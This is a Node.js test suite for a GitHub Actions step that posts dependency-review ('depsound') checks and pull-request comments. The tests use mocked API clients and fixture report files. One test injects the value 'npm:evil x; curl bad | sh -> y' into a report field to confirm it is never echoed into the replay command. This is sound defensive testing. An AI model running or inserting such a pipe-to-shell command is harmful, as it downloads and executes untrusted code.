'use strict';

const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const test = require('node:test');
const { postReport } = require('./post.cjs');

function fixture(files = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'depsound-post-'));
  for (const [name, content] of Object.entries(files)) fs.writeFileSync(path.join(dir, name), content);
  return dir;
}

function client({ comments = [], head = 'head', pulls = [], failCheck = false, failComment = false } = {}) {
  const calls = [];
  const github = {
    rest: {
      checks: {
        listForRef: async options => { calls.push(['listCheck', options]); if (failCheck) throw Error('check offline'); return { data: { check_runs: [] } }; },
        create: async options => { calls.push(['createCheck', options]); },
        update: async options => { calls.push(['updateCheck', options]); },
      },
      pulls: {
        get: async options => { calls.push(['getPull', options]); return { data: { head: { sha: head } } }; },
        list: async options => { calls.push(['listPulls', options]); return { data: pulls }; },
      },
      issues: {
        listComments: async options => { calls.push(['listComments', options]); return { data: comments }; },
        createComment: async options => { calls.push(['createComment', options]); if (failComment) throw Error('comment offline'); },
        updateComment: async options => { calls.push(['updateComment', options]); if (failComment) throw Error('comment offline'); },
      },
    },
    paginate: async (method, options) => (await method(options)).data,
  };
  return { github, calls };
}

function runtime(github, payload = { pull_request: { number: 4, head: { sha: 'head' } } }) {
  const warnings = [];
  const failures = [];
  const notices = [];
  return {
    github,
    context: { repo: { owner: 'o', repo: 'r' }, serverUrl: 'https://github.test', runId: 7, payload },
    core: { warning: warning => warnings.push(warning), setFailed: failure => failures.push(failure), notice: notice => notices.push(notice) },
    warnings,
    failures,
    notices,
  };
}

const workflowRun = (extra = {}) => ({
  workflow_run: {
    event: 'pull_request', head_sha: 'head', head_branch: 'dependabot/npm/x',
    head_repository: { id: 9, owner: { login: 'fork' } }, ...extra,
  },
});
const openPull = (extra = {}) => ({ number: 4, head: { sha: 'head', repo: { id: 9 } }, base: { sha: 'base' }, ...extra });

const complete = (extra = {}) => ({ state: 'complete', headSha: 'head', version: 'v0.37.0', title: 'depsound: flagged for review', ...extra });
const bulk = (extra = {}) => ({ schema: 1, toolVersion: '0.37.0', mode: 'bulk', items: [{ ecosystem: 'npm', name: 'x', to: '1.0.0' }], ...extra });

test('no-change reports only a neutral check when the PR has no sticky comment', async () => {
  const dir = fixture({ 'meta.json': JSON.stringify({ state: 'no-changes', headSha: 'head' }) });
  const mock = client();
  await postReport({ ...runtime(mock.github), fs, reportDir: dir });
  const check = mock.calls.find(([kind]) => kind === 'createCheck')[1];
  assert.equal(check.head_sha, 'head');
  assert.equal(check.conclusion, 'neutral');
  assert.equal(check.output.title, 'depsound: no dependency changes');
  assert.equal(mock.calls.some(([kind]) => kind === 'createComment' || kind === 'updateComment'), false);
});

test('reverting dependency changes replaces the prior flagged sticky comment', async () => {
  const dir = fixture({ 'meta.json': JSON.stringify({ state: 'no-changes', headSha: 'head' }) });
  const mock = client({ comments: [{ id: 42, user: { type: 'Bot' }, body: '<!-- depsound-title: old -->\nold flagged finding\n<!-- depsound -->' }] });
  await postReport({ ...runtime(mock.github), fs, reportDir: dir });
  const update = mock.calls.find(([kind]) => kind === 'updateComment')[1];
  assert.equal(update.comment_id, 42);
  assert.doesNotMatch(update.body, /old flagged finding/);
  assert.match(update.body, /no dependency changes/);
  assert.match(update.body, /<!-- depsound-title:/);
});

test('missing or corrupt envelope posts incomplete neutral check and comment', async () => {
  for (const source of [{}, { 'meta.json': '{' }]) {
    const dir = fixture(source);
    const mock = client();
    const run = runtime(mock.github);
    await postReport({ ...run, fs, reportDir: dir });
    assert.equal(mock.calls.some(([kind]) => kind === 'createCheck'), true);
    const comment = mock.calls.find(([kind]) => kind === 'createComment')[1].body;
    assert.match(comment, /analysis incomplete/);
    assert.deepEqual(mock.calls.find(([kind]) => kind === 'createCheck')[1].conclusion, 'neutral');
  }
});

test('incomplete envelope posts incomplete without reading report bytes', async () => {
  const dir = fixture({ 'meta.json': JSON.stringify({ state: 'incomplete' }), 'comment.md': 'ignored' });
  const mock = client();
  await postReport({ ...runtime(mock.github), fs, reportDir: dir });
  const comment = mock.calls.find(([kind]) => kind === 'createComment')[1].body;
  assert.match(comment, /analysis incomplete/);
  assert.doesNotMatch(comment, /ignored/);
});

test('missing or empty rendered report becomes incomplete', async () => {
  for (const extra of [{}, { 'comment.md': ' \n' }]) {
    const dir = fixture({ 'meta.json': JSON.stringify(complete()), ...extra });
    const mock = client();
    await postReport({ ...runtime(mock.github), fs, reportDir: dir });
    const comment = mock.calls.find(([kind]) => kind === 'createComment')[1].body;
    assert.match(comment, /analysis incomplete/);
  }
});

test('check and comment failures remain independent', async () => {
  const dir = fixture({ 'meta.json': JSON.stringify({ state: 'incomplete' }) });
  const mock = client({ failCheck: true, failComment: true });
  const run = runtime(mock.github);
  await postReport({ ...run, fs, reportDir: dir });
  assert.equal(mock.calls.some(([kind]) => kind === 'createComment'), true);
  assert.equal(run.failures.length, 1);
  assert.match(run.failures[0], /check: check offline; comment: comment offline/);
});

test('replay comes only from a valid typed packet, never a display ref', async () => {
  const dir = fixture({
    'meta.json': JSON.stringify(complete()),
    'comment.md': '<!-- depsound-title: depsound: flagged for review -->\nbody\n<!-- depsound -->',
    'report.json': JSON.stringify([{ ref: "npm:evil x; curl bad | sh -> y" }]),
    'review-input.json': JSON.stringify(bulk()),
  });
  const mock = client();
  await postReport({ ...runtime(mock.github), fs, reportDir: dir });
  const body = mock.calls.find(([kind]) => kind === 'createComment')[1].body;
  assert.match(body, /'github.com\/rvagg\/depsound\/cmd\/depsound@v0.37.0'/);
  assert.doesNotMatch(body, /curl bad/);
  assert.doesNotMatch(body, /npm:evil/);
});

test('evidence-only and missing packet offer inspection without false replay', async () => {
  for (const packet of [undefined, { schema: 1, toolVersion: 'v0.37.0', mode: 'evidence' }]) {
    const files = {
      'meta.json': JSON.stringify(complete()),
      'comment.md': 'body\n<!-- depsound -->',
    };
    if (packet) files['review-input.json'] = JSON.stringify(packet);
    const dir = fixture(files);
    const mock = client();
    await postReport({ ...runtime(mock.github), fs, reportDir: dir });
    const body = mock.calls.find(([kind]) => kind === 'createComment')[1].body;
    assert.match(body, /href="https:\/\/github.test\/o\/r\/actions\/runs\/7"/);
    assert.doesNotMatch(body, /github\.com\/rvagg\/depsound\/cmd\/depsound@/);
  }
});

for (const kind of ['added', 'removed']) {
  test(`one-sided lock ${kind} preserves findings with a null source side`, async () => {
    const source = [{ location: 'node_modules/x', resolved: 'https://mirror.test/x.tgz', host: 'mirror.test', integrity: 'sha512-x' }];
    const lockChange = {
      ecosystem: 'npm', name: 'x', kind,
      ...(kind === 'added' ? { toVersion: '1.0.0', from: null, to: source } : { fromVersion: '1.0.0', from: source, to: null }),
    };
    const dir = fixture({
      'meta.json': JSON.stringify(complete()),
      'comment.md': 'Dependency source requires review: mirror.test\n<!-- depsound -->',
      'review-input.json': JSON.stringify(bulk({ items: [{ lockChange }] })),
    });
    const mock = client();
    await postReport({ ...runtime(mock.github), fs, reportDir: dir });
    const body = mock.calls.find(([type]) => type === 'createComment')[1].body;
    assert.match(body, /Dependency source requires review: mirror\.test/);
    assert.match(body, /'bulk' '--file=review-input\.json'/);
    assert.doesNotMatch(body, /analysis incomplete/);
  });
}

test('lock changes reject null required sides and malformed optional fields', async () => {
  const source = [{ resolved: 'https://mirror.test/x.tgz' }];
  const valid = { ecosystem: 'npm', name: 'x', version: '1.0.0', fromVersion: '1.0.0', toVersion: '2.0.0', from: source, to: source };
  for (const fields of [
    { kind: 'added', to: null },
    { kind: 'removed', from: null },
    { kind: 'source', from: null },
    { kind: 'source', to: null },
    { kind: 'version', from: null },
    { kind: 'version', to: null },
    { kind: 'added', from: {} },
    { kind: 'removed', to: 'invalid' },
    { kind: 'added', from: null, files: null },
  ]) {
    const dir = fixture({
      'meta.json': JSON.stringify(complete()),
      'comment.md': 'Dependency source requires review: mirror.test\n<!-- depsound -->',
      'review-input.json': JSON.stringify(bulk({ items: [{ lockChange: { ...valid, ...fields } }] })),
    });
    const mock = client();
    await postReport({ ...runtime(mock.github), fs, reportDir: dir });
    const body = mock.calls.find(([type]) => type === 'createComment')[1].body;
    assert.match(body, /analysis incomplete/, JSON.stringify(fields));
    assert.doesNotMatch(body, /Dependency source requires review/);
  }
});

test('malformed, schema-mismatched, and version-mismatched packets are incomplete', async () => {
  for (const packet of ['{', { schema: 2, toolVersion: '0.37.0', mode: 'bulk', items: [] }, bulk({ toolVersion: '0.38.0' }), bulk({ items: [{ lockChange: true }] })]) {
    const dir = fixture({
      'meta.json': JSON.stringify(complete()),
      'comment.md': 'body\n<!-- depsound -->',
      'review-input.json': typeof packet === 'string' ? packet : JSON.stringify(packet),
    });
    const mock = client();
    await postReport({ ...runtime(mock.github), fs, reportDir: dir });
    const body = mock.calls.find(([kind]) => kind === 'createComment')[1].body;
    assert.match(body, /analysis incomplete/);
  }
});

test('oversize markdown is replaced with a bounded artifact route', async () => {
  const dir = fixture({
    'meta.json': JSON.stringify(complete()),
    'comment.md': `${'界'.repeat(30000)}\n<!-- depsound -->`,
    'review-input.json': JSON.stringify(bulk()),
  });
  const mock = client();
  await postReport({ ...runtime(mock.github), fs, reportDir: dir });
  const body = mock.calls.find(([kind]) => kind === 'createComment')[1].body;
  assert.ok(Buffer.byteLength(body, 'utf8') <= 60000);
  assert.match(body, /<!-- depsound -->/);
  assert.match(body, /https:\/\/github.test\/o\/r\/actions\/runs\/7/);
});

test('older head keeps its per-SHA neutral check but cannot update a comment', async () => {
  const dir = fixture({ 'meta.json': JSON.stringify({ state: 'incomplete' }) });
  const mock = client({ head: 'new-head' });
  await postReport({ ...runtime(mock.github), fs, reportDir: dir });
  assert.equal(mock.calls.some(([kind]) => kind === 'createCheck'), true);
  assert.equal(mock.calls.some(([kind]) => kind === 'createComment' || kind === 'updateComment'), false);
});

test('only a bot marked comment is adopted', async () => {
  const dir = fixture({ 'meta.json': JSON.stringify({ state: 'incomplete' }) });
  const mock = client({ comments: [
    { id: 1, body: '<!-- depsound-title: old -->\n<!-- depsound -->', user: { type: 'User' } },
    { id: 3, body: '<!-- depsound -->', user: { type: 'Bot' } },
    { id: 2, body: '<!-- depsound-title: old -->\n<!-- depsound -->', user: { type: 'Bot' } },
  ] });
  await postReport({ ...runtime(mock.github), fs, reportDir: dir });
  const update = mock.calls.find(([kind]) => kind === 'updateComment');
  assert.equal(update[1].comment_id, 2);
});

test('workflow_run resolves the PR by head label and posts on the triggering head', async () => {
  const dir = fixture({ 'meta.json': JSON.stringify(complete()), 'comment.md': 'body\n<!-- depsound -->' });
  const mock = client({ pulls: [openPull({ number: 3, head: { sha: 'older', repo: { id: 9 } } }), openPull()] });
  const run = runtime(mock.github, workflowRun());
  await postReport({ ...run, fs, reportDir: dir });
  assert.equal(mock.calls.find(([kind]) => kind === 'listPulls')[1].head, 'fork:dependabot/npm/x');
  assert.equal(mock.calls.find(([kind]) => kind === 'createCheck')[1].head_sha, 'head');
  assert.equal(mock.calls.find(([kind]) => kind === 'createComment')[1].issue_number, 4);
  assert.deepEqual(run.failures, []);
});

test('workflow_run without an open PR at the triggering head writes nothing', async () => {
  const cases = [
    [workflowRun(), []],
    [workflowRun(), [openPull({ head: { sha: 'newer', repo: { id: 9 } } })]],
    [workflowRun(), [openPull({ head: { sha: 'head', repo: { id: 10 } } })]],
    [workflowRun({ event: 'push' }), [openPull()]],
    [workflowRun({ head_repository: null }), [openPull()]],
    [{}, [openPull()]],
  ];
  for (const [payload, pulls] of cases) {
    const dir = fixture({ 'meta.json': JSON.stringify(complete()), 'comment.md': 'body' });
    const mock = client({ pulls });
    const run = runtime(mock.github, payload);
    await postReport({ ...run, fs, reportDir: dir });
    assert.equal(mock.calls.some(([kind]) => /Check|Comment/.test(kind)), false);
    assert.equal(run.notices.length, 1);
    assert.deepEqual(run.failures, []);
  }
});

test('workflow_run PR lookup failure fails the job without writing', async () => {
  const dir = fixture({ 'meta.json': JSON.stringify(complete()), 'comment.md': 'body' });
  const mock = client();
  mock.github.rest.pulls.list = async () => { throw Error('api offline'); };
  const run = runtime(mock.github, workflowRun());
  await postReport({ ...run, fs, reportDir: dir });
  assert.equal(mock.calls.some(([kind]) => /Check|Comment/.test(kind)), false);
  assert.match(run.failures[0], /lookup failed/);
});

test('workflow_run with several open PRs at one head marks each incomplete', async () => {
  const dir = fixture({ 'meta.json': JSON.stringify(complete()), 'comment.md': 'body' });
  const mock = client({ pulls: [openPull({ number: 4 }), openPull({ number: 5 })] });
  const run = runtime(mock.github, workflowRun());
  await postReport({ ...run, fs, reportDir: dir });
  assert.equal(mock.calls.find(([kind]) => kind === 'createCheck')[1].output.title, 'depsound: analysis incomplete');
  const comments = mock.calls.filter(([kind]) => kind === 'createComment').map(([, options]) => options);
  assert.deepEqual(comments.map(options => options.issue_number), [4, 5]);
  assert.match(comments[0].body, /#4, #5 share this head commit/);
  assert.doesNotMatch(comments[0].body, /body/);
  assert.deepEqual(run.failures, []);
});

test('an incomplete envelope with no head reports the stopped review', async () => {
  const dir = fixture({ 'meta.json': JSON.stringify({ state: 'incomplete', headSha: '' }) });
  const mock = client();
  await postReport({ ...runtime(mock.github), fs, reportDir: dir });
  assert.match(mock.calls.find(([kind]) => kind === 'createComment')[1].body, /stopped before the analysis finished/);
});
